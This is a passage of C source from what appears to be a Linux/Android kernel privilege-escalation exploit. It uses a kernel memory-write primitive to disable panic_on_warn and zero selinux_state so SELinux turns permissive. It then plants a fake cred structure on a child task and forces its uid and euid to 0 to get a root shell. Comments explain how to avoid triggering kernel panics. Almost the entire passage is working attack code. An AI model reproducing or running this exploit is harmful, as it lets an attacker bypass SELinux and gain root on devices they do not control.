                rep.magic != CHILD_MAGIC)
            {
                logf("[!] round %d: no child report\n", round);
                break;
            }
            logf("[+] round %d: child uid=%d euid=%d\n", round, rep.uid,
                 rep.euid);
            if (rep.uid == 0)
                ok = 1;
        }
        if (!ok)
            park_forever("cred write never landed");
    }
    else
    {
        struct plant_res fc;
        int active = 0, both = 0;
        struct child_report last;

        if (!g_child_task)
            park_forever("child task not leaked");
        memset(&fc, 0, sizeof(fc));
        memset(&last, 0, sizeof(last));
        if (!g_slide)
            park_forever("no KASLR slide");
        /*
         * Turn SELinux permissive and clear panic_on_warn BEFORE the fake
         * cred plant: the self-parent rb_erase trips RB_EMPTY_NODE WARN in
         * timerqueue_del(), and with panic_on_warn=1 that WARN kills the
         * kernel inside release_task() before rb_erase() reaches the target.
         *
         * The zero write must hit selinux_state at offset 0.  The old
         * target selinux_state-7 also zeroed 7 bytes of the last bucket of
         * sel_netport_hash (which sits right before selinux_state) and
         * caused a delayed list_add BUG / kernel panic in sel_netport_sid()
         * on the next DNS bind hashing to that bucket.  Writing at the
         * struct start only clears enforcing/checkreqprot/initialized and
         * policycap[0..4]; runtime enforcement still follows `enforcing`,
         * which the stage script sets back to 1 after late-load.
         */
        if (read_panic_on_warn() > 0)
            stage_write(kp->panic_on_warn_static + g_slide, 0,
                        "panic_on_warn", raw, NULL);
        for (int round = 1; round <= 8; round++)
        {
            char eb[8] = {0};
            int fd = open("/sys/fs/selinux/enforce", O_RDONLY);

            if (fd >= 0)
            {
                (void)!read(fd, eb, sizeof(eb) - 1);
                close(fd);
            }
            if (eb[0] == '0')
                break;
            logf("[fake] selinux still %s; plant %d\n", eb[0] ? eb : "?",
                 round);
            stage_write(kp->selinux_state_static + g_slide, 0,
                        "selinux", raw, NULL);
        }
        /*
         * selinux_state[0..7] are now zero: enforcing=0 (permissive),
         * checkreqprot=0, initialized=0 and policycap[0..4]=0.  Put a
         * nonzero value back into the initialized byte (offset 2) with the
         * pointer-write plant: otherwise security_context_to_sid() returns
         * SECINITSID_KERNEL for every context and KernelSU cannot resolve
         * u:r:ksu:s0 (su would stay in the kernel domain).  The 8-byte
         * pointer also dirties the policycap bools; the stage script
         * reloads the stock policy from /sys/fs/selinux/policy right after
         * this (while permissive) which restores the exact capability
         * bitmap via security_load_policycaps().
         */
        stage_write(kp->selinux_state_static + g_slide + 2, 3,
                    "selinux_init", raw, NULL);
        for (int round = 1; round <= 8 && !active; round++)
        {
            struct child_report rep;
            struct pollfd pf = {.fd = st_fd, .events = POLLIN};

            if (stage_write(g_child_task + kp->off_task_cred, 2, "fake_cred",
                            raw, &fc))
                break;
            if (write(go_fd, "A", 1) != 1)
                break;
            memset(&rep, 0, sizeof(rep));
            if (poll(&pf, 1, 5000) <= 0 ||
                read(st_fd, &rep, sizeof(rep)) != (ssize_t)sizeof(rep) ||
                rep.magic != CHILD_MAGIC)
                break;
            logf("[fake] round %d: child uid=%d euid=%d\n", round, rep.uid,
                 rep.euid);
            if (rep.uid != 2000)
                active = 1;
        }
        if (!active)
            park_forever("fake cred write never landed");
        logf("[+] fake cred A=%#llx\n", fc.A);
        for (int round = 1; round <= 14 && !both; round++)
        {
            struct child_report rep;
            struct pollfd pf = {.fd = st_fd, .events = POLLIN};
            int need_uid = last.magic == 0 || last.uid != 0;
            int need_euid = last.magic == 0 || last.euid != 0;

            if (need_uid)
                stage_write(fc.A + kp->cred_uid_off, 0, "fake_uid", raw, NULL);
            if (need_euid)
                stage_write(fc.A + 0x14, 0, "fake_euid", raw, NULL);
            if (write(go_fd, "A", 1) != 1)
                break;
            memset(&rep, 0, sizeof(rep));
            if (poll(&pf, 1, 5000) <= 0 ||
                read(st_fd, &rep, sizeof(rep)) != (ssize_t)sizeof(rep) ||
                rep.magic != CHILD_MAGIC)
                break;
            logf("[fake] fix round %d: child uid=%d euid=%d\n", round,
                 rep.uid, rep.euid);
            last = rep;
            if (rep.uid == 0 && rep.euid == 0)
                both = 1;
        }
        if (!both)
            park_forever("fake uid/euid fix never landed");
    }
    if (!g_fake_stage)
    {
        logf("[+] cred writes landed, waking child\n");
        if (write(go_fd, "A", 1) != 1)
            logf("[!] child wake write failed\n");
    }
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
        {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        }
        else
        {
            logf("[!] child report missing (n=%zd)\n", rn);
        }
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    if (g_fake_stage)
        park_forever("fake cred page held; reboot to clean");
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}
